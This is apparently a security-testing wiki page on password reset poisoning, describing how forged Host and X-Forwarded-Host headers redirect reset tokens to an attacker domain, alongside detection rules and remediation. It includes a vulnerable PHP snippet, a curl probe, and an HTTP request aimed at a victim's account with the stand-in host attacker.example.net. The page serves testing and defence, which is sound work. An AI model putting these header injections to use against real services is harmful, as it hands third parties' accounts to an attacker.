# Password Reset Poisoning

The application builds the reset link from the `Host` header of the request that asked for it. The attacker controls that header, so the attacker chooses which domain the victim's token is delivered to.

> [!warning] Authorised use only
> This attack sends a real person a real email containing a link to a domain you control, and its success is measured by them clicking it. That is unsolicited contact with a third party under a false pretext — a social-engineering action, not merely a technical one. It requires explicit scope covering both the header injection and the email delivery, and any token captured must be treated as a live credential.

---

## Overview

The application does something that looks unavoidable: it needs an absolute URL in the email, and it takes the hostname from the request:

```php
// VULNERABLE — the link's domain comes from the client.
$link = 'https://' . $_SERVER['HTTP_HOST'] . '/reset?token=' . $token;
mail($user->email, 'Reset your password', $link);
```

The `Host` header is part of the request. Anyone can set it. So an attacker requests a reset *for the victim*, supplies their own hostname, and the victim receives a genuine, correctly-addressed email from the real service — containing a link to the attacker's server:

```text
https://attacker.example.net/reset?token=a1b2c3...
```

Nothing about the email is forged. It arrives from the right sender, passes SPF and DKIM, and contains a token the application legitimately issued. The only thing wrong is the hostname, which no user checks.

Two variants matter, and they differ in how much the attacker needs from the victim:

| Variant | Requires the victim to click? | Where the token goes |
| --- | --- | --- |
| **Reflected** — link points at the attacker's host | Yes | Attacker's web log, when clicked |
| **Dangling markup / referrer leak** | Sometimes | Third-party host, via `Referer` or a loaded asset |

Classification: [CWE-640](https://cwe.mitre.org/data/definitions/640.html) *Weak Password Recovery Mechanism*, with the mechanism at [CWE-644](https://cwe.mitre.org/data/definitions/644.html) *Improper Neutralization of HTTP Headers*. `WSTG-ATHN-09`; **A07:2021 — Identification and Authentication Failures**.

---

## How It Works

### The headers that carry it

`Host` is the obvious one, and it is often the least likely to work — a correctly configured server rejects an unrecognised `Host` before the application sees it. The forwarding headers are the productive targets, because a proxy or framework rewrites `Host` from them precisely so applications *can* trust it:

```text
Host
X-Forwarded-Host          ← the most common in practice
X-Host
X-Forwarded-Server
X-HTTP-Host-Override
Forwarded: host=...
```

Duplicate `Host` headers are also worth testing, since the front end and the application may disagree about which one wins — the same parser-discrepancy thinking as [[URL-based-access-control-can-be-circumvented]].

### Why the token is what matters

The email is a delivery mechanism for a credential. Once the attacker has the token they visit the *real* site with it and set a new password. The victim's mailbox was never accessed and their password was never guessed — the application handed the credential to the wrong place.

### The variant that needs no click

Where the reset *page* loads third-party assets, or where the token appears in a URL that a browser will send onward, the token can leak through the `Referer` header without any attacker-controlled domain at all. That is a separate finding worth checking on every reset page: `Referrer-Policy: no-referrer` and no external assets.

---

## Finding It

**1. Request a reset for an account you control and read the email.** Note the exact hostname in the link — that is the value you are trying to change.

**2. Repeat with an injected header, one at a time.**

```bash
curl -sS -o /dev/null \
  -H 'X-Forwarded-Host: collaborator.example.net' \
  -d "email=$MY_EMAIL" \
  https://target.example.com/forgot-password
```

Then read the email that arrives. If the link's hostname changed, the finding is confirmed — against your own account, with no third party involved. **Do this before ever targeting another address.**

**3. Sweep the header list** above. Applications commonly honour exactly one.

**4. Try duplicate `Host` headers** and `Host: target.example.com:@attacker.example.net` style tricks, where the parser splits differently than intended.

**5. Check for partial poisoning.** Some applications validate the hostname but interpolate a path or port from the request, which can still be enough to redirect the click.

**6. Check the referrer path independently.** Load the genuine reset page and watch for outbound requests carrying the token in `Referer`.

> [!important] Prove it on your own account
> The entire finding is demonstrable using an address you control: inject the header, receive the email, observe the changed hostname. There is no need to send a poisoned link to anyone else to establish that the vulnerability exists — and on a real engagement, doing so without explicit written agreement is out of scope.

---

## Exploitation

### The attack sequence

1. The attacker submits a reset request naming the **victim's** address, with a header pointing at a host they control.
2. The application generates a genuine token for the victim and emails a link built around the attacker's hostname.
3. The victim receives a legitimate-looking email from the real service and clicks.
4. The attacker's web server logs the request, including the token in the query string.
5. The attacker visits the **real** application with that token and sets a new password.

```http
POST /forgot-password HTTP/1.1
Host: target.example.com
X-Forwarded-Host: attacker.example.net
Content-Type: application/json

{"email":"victim@example.com"}
```

The email that arrives contains:

```text
https://attacker.example.net/reset?token=REDACTED
```

And the attacker's log records:

```text
GET /reset?token=REDACTED HTTP/1.1  —  from the victim's browser
```

### Where it is used without a click

If the reset link is fetched automatically — by a mail client prefetching links, an email security scanner following URLs, or a link-preview service — the token reaches the attacker's log with no human involvement at all. Corporate mail scanners doing exactly this have turned click-required poisoning into click-free poisoning in real incidents.

---

## Impact

- **Account takeover**, with the application itself delivering the credential to the attacker.
- **Highly credible phishing**, because the email is genuine: correct sender, valid SPF/DKIM, expected content, arriving exactly when a reset was requested.
- **Bypasses password strength and rate limiting entirely** — nothing is guessed.
- **Bypasses MFA**, where the reset flow does not require a second factor.
- **Mass exploitation**, since the attacker can request resets for every address they hold.
- **Click-free in some environments**, where security scanners or mail clients prefetch the link.

---

## Detection

This is one of the more detectable authentication attacks, because the poisoned value passes through your own infrastructure twice — once as an inbound header, once as an outbound link.

- **Log the hostname used to build every outbound link — the decisive rule.** Compare it against an allow-list of your own domains at the moment of sending. Anything else is poisoning, caught *before* the victim receives the email, which makes this the only detection that prevents rather than records harm. It is a few lines in the mail-sending path.
- **Forwarding headers from untrusted hops.** `X-Forwarded-Host`, `X-Host`, `Forwarded` and relatives arriving from a socket address outside your proxy allow-list have no legitimate explanation on a first-party application. Log them as received alongside the real socket IP.
- **`Host` values outside your known set.** Your server knows which hostnames it serves. Requests carrying anything else — especially on `/forgot-password` — are probing.
- **Reset requested from one source for many different accounts.** The attacker submits resets on behalf of victims, so the requesting source never matches the account owner's usual context. Many accounts from one source in a window is the mass-exploitation shape.
- **Token redeemed from a different context than the request.** The reset was requested from one address and device; the token is presented from another. Not conclusive on its own — people move between devices — but strong in combination with the header signals.
- **Duplicate `Host` headers** on any request, which is a parser-discrepancy probe and has no benign form.

> [!note]
> **What normal traffic looks like.** Behind a CDN or load balancer, forwarding headers arrive constantly and legitimately — the signal is their arrival from an *untrusted* hop, or a value outside your domain allow-list, not their presence. Multi-tenant and white-label deployments serve many legitimate hostnames; the allow-list must be the configured set, which is exactly the list the fix requires you to maintain anyway.

---

## Remediation

### 1. Build links from configuration, never from the request

The single fix. A server-side base URL from configuration, with no client input in the path:

```text
RESET_BASE_URL = "https://target.example.com"     # configuration, not a header
link = RESET_BASE_URL + "/reset?token=" + token
```

For multi-tenant applications, resolve the hostname from the **account's** tenant record — the account is known, so the correct domain is knowable without asking the client.

### 2. Validate `Host` against an allow-list at the edge

Reject requests whose `Host` is not a hostname you serve, before the application sees them. Configure this in the web server or load balancer, and reject rather than default.

### 3. Strip forwarding headers at the perimeter

The outermost proxy discards client-supplied `X-Forwarded-Host`, `X-Host`, `Forwarded` and relatives, then sets its own. Configure your framework's trusted-proxy setting explicitly.

### 4. Set `Referrer-Policy: no-referrer` on the reset page

And serve no third-party assets from it, so the token cannot leak onward even from a legitimate link.

### 5. Prefer a token the user enters over a link they click

A short code typed into a page they navigated to themselves cannot be redirected by a hostname at all. It trades some convenience for removing this class entirely.

### 6. Bind, expire and single-use the token

So a captured token has the shortest possible useful life — see [[Password-Reset]].

### 7. Alert on the outbound hostname

Implement the allow-list check from Detection as a monitored counter. After the fix it should be permanently zero.

---

## References

- [PortSwigger Web Security Academy — Password reset poisoning](https://portswigger.net/web-security/authentication/other-mechanisms/lab-password-reset-poisoning-via-middleware)
- [PortSwigger Research — Practical HTTP Host header attacks (Carlos Bueno / James Kettle)](https://portswigger.net/research/practical-http-host-header-attacks)
- [OWASP WSTG — 4.4.9 Testing for Weak Password Change or Reset Functionalities (WSTG-ATHN-09)](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/04-Authentication_Testing/09-Testing_for_Weak_Password_Change_or_Reset_Functionalities)
- [OWASP Cheat Sheet — Forgot Password](https://cheatsheetseries.owasp.org/cheatsheets/Forgot_Password_Cheat_Sheet.html)
- [OWASP Top 10 2021 — A07 Identification and Authentication Failures](https://owasp.org/Top10/A07_2021-Identification_and_Authentication_Failures/)
- [RFC 9110 §7.2 — the `Host` header field](https://www.rfc-editor.org/rfc/rfc9110.html#name-host-and-authority)
- [RFC 7239 — Forwarded HTTP Extension](https://www.rfc-editor.org/rfc/rfc7239.html)
- [CWE-640 — Weak Password Recovery Mechanism for Forgotten Password](https://cwe.mitre.org/data/definitions/640.html)
- [CWE-644 — Improper Neutralization of HTTP Headers for Scripting Syntax](https://cwe.mitre.org/data/definitions/644.html)

---

## Related

- [[Password-Reset-Poisoning-via-middleware]] — the worked lab, using `X-Forwarded-Host`.
- [[Password-Reset]] — the workflow and its five failure families.
- [[Password-Reset-Broken-Logic]] — the token-binding failure, reached without any header trick.
- [[URL-based-access-control-can-be-circumvented]] — the same forwarding-header trust failure, against access control.
- [[Username-Enumeration-via-Response-Timing]] — forged client-address headers defeating a rate limiter.
- [[Testing-for-Bypassing-Authentication-Schema]] — the broader bypass methodology.
- [[Authentication-Testing]] — the module model.
